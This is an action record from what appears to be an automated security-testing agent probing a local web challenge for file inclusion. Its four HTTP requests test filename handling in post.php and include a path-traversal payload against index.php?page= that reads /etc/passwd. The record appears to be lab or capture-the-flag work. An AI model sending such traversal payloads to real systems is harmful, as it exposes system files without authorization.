# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_static_jpg","params":{"max-body-size":300,"packet":"GET /post.php?id=static/images/script_kiddie.jpg HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"验证 include 是否从站点根目录拼接完整路径","tool_name":"do_http_request"},{"identifier":"id_base64_scriptkiddie","params":{"max-body-size":300,"packet":"GET /post.php?id=U2NyaXB0S2lkZGllLnBocA%3D%3D HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"验证 id 是否被 base64 解码（Encoder64 主题）","tool_name":"do_http_request"},{"identifier":"id_dot_slash","params":{"max-body-size":300,"packet":"GET /post.php?id=./ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"验证 ./ 前缀是否被允许","tool_name":"do_http_request"},{"identifier":"index_page_traversal","params":{"max-body-size":300,"packet":"GET /index.php?page=../../../../etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"检查 index.php page 参数是否为另一 LFI 入口","tool_name":"do_http_request"}],"identifier":"probe_include_semantics"}
```

